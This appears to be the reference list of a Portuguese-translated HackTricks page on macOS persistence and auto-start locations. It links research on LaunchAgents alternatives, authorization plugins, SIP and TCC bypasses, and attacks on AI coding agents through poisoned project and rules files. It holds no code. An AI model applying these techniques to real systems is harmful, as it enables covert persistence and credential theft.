- [5] [Além dos bons e velhos LaunchAgents - 20 - preferências do Terminal](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Além dos bons e velhos LaunchAgents - 13 - plug-ins de áudio](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Plug-ins de unidade de áudio (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Além dos bons e velhos LaunchAgents - 12 - Plugins do QuickLook](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Além dos bons e velhos LaunchAgents - 22 - LoginHook e LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Além dos bons e velhos LaunchAgents - 4 - tarefas cron](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Além dos bons e velhos LaunchAgents - 2 - inicialização do iTerm2](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Além dos bons e velhos LaunchAgents - 7 - plugins do xbar](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Além dos bons e velhos LaunchAgents - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Além dos bons e velhos LaunchAgents - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Além dos bons e velhos LaunchAgents - 3 - Itens de início de sessão](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Além dos bons e velhos LaunchAgents - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Além dos bons e velhos LaunchAgents - 24 - Ações de Pasta](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Ações de Pasta para persistência no macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Além dos bons e velhos LaunchAgents - 27 - atalhos do Dock](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Além dos bons e velhos LaunchAgents - 17 - Seletores de cor](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Além dos bons e velhos LaunchAgents - 26 - Plugins de sincronização do Finder](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Analisando a persistência do "Mac File Opener" (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Além dos bons e velhos LaunchAgents - 16 - Protetor de tela](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Preservando seu acesso: protetores de tela para persistência no macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Além dos bons e velhos LaunchAgents - 11 - Importadores do Spotlight](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Além dos bons e velhos LaunchAgents - 9 - Painel de preferências](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Além dos bons e velhos LaunchAgents - 19 - Scripts periódicos](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Além dos bons e velhos LaunchAgents - 5 - Módulos de autenticação conectáveis (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Além dos bons e velhos LaunchAgents - 28 - Plugins de autorização](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Roubo persistente de credenciais com plugins de autorização (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Além dos bons e velhos LaunchAgents - 30 - O arquivo de configuração man - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Além dos bons e velhos LaunchAgents - 25 - Módulos do Apache2](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Além dos bons e velhos LaunchAgents - 31 - Estrutura de auditoria BSM](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Além dos bons e velhos LaunchAgents - 23 - emond, o daemon de monitoramento de eventos](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Além dos bons e velhos LaunchAgents - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Além dos bons e velhos LaunchAgents - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Além dos bons e velhos LaunchAgents - 10 - Arquivos de script de aplicativos](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Além dos bons e velhos LaunchAgents - 32 - Plugins de blocos do Dock](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Além dos bons e velhos LaunchAgents - 33 - Widgets](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Além dos bons e velhos LaunchAgents - 34 - Tarefas de inicialização do launchd](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Além dos bons e velhos LaunchAgents - 35 - Persistência por meio da NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Usando e-mail para persistência no OS X (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Modificação suspeita de plist de regra do Apple Mail (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Perfis maliciosos - uma das ameaças mais graves para Macs (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [A Arte do Malware para Mac, vol. 1 - Cap. 0x2 Persistência (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Analisando CVE-2024-44243, um desvio do SIP do macOS por meio de extensões do kernel (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [RCE e exfiltração de token de API por meio de arquivos de projeto do Claude Code (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Nova vulnerabilidade no GitHub Copilot e no Cursor - backdoor em arquivo de regras (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - Métodos alternativos de instalação (extensões externas)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Remover ExtensionInstallForcelist do Chrome no Mac (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Sobre escrever plugins do Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Exploração remota de Macs por meio de esquemas de URL personalizados (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Duas técnicas de persistência no macOS que abusam de plugins (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Exemplo mínimo de DAL do CoreMediaIO (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight: Análise de uma vulnerabilidade do TCC do macOS baseada no Spotlight (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Documentação do módulo `site` do Python (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [Do Spotlight ao Apple Intelligence — explorando uma vulnerabilidade de dia zero para roubar os dados que alimentam a IA do macOS](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — Arquivos de configuração de inicialização de pacotes](https://peps.python.org/pep-0829/)
- [59] [Documentação do `site` do Python 3.15 — pontos de entrada na inicialização](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 e arquivos `.start`](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
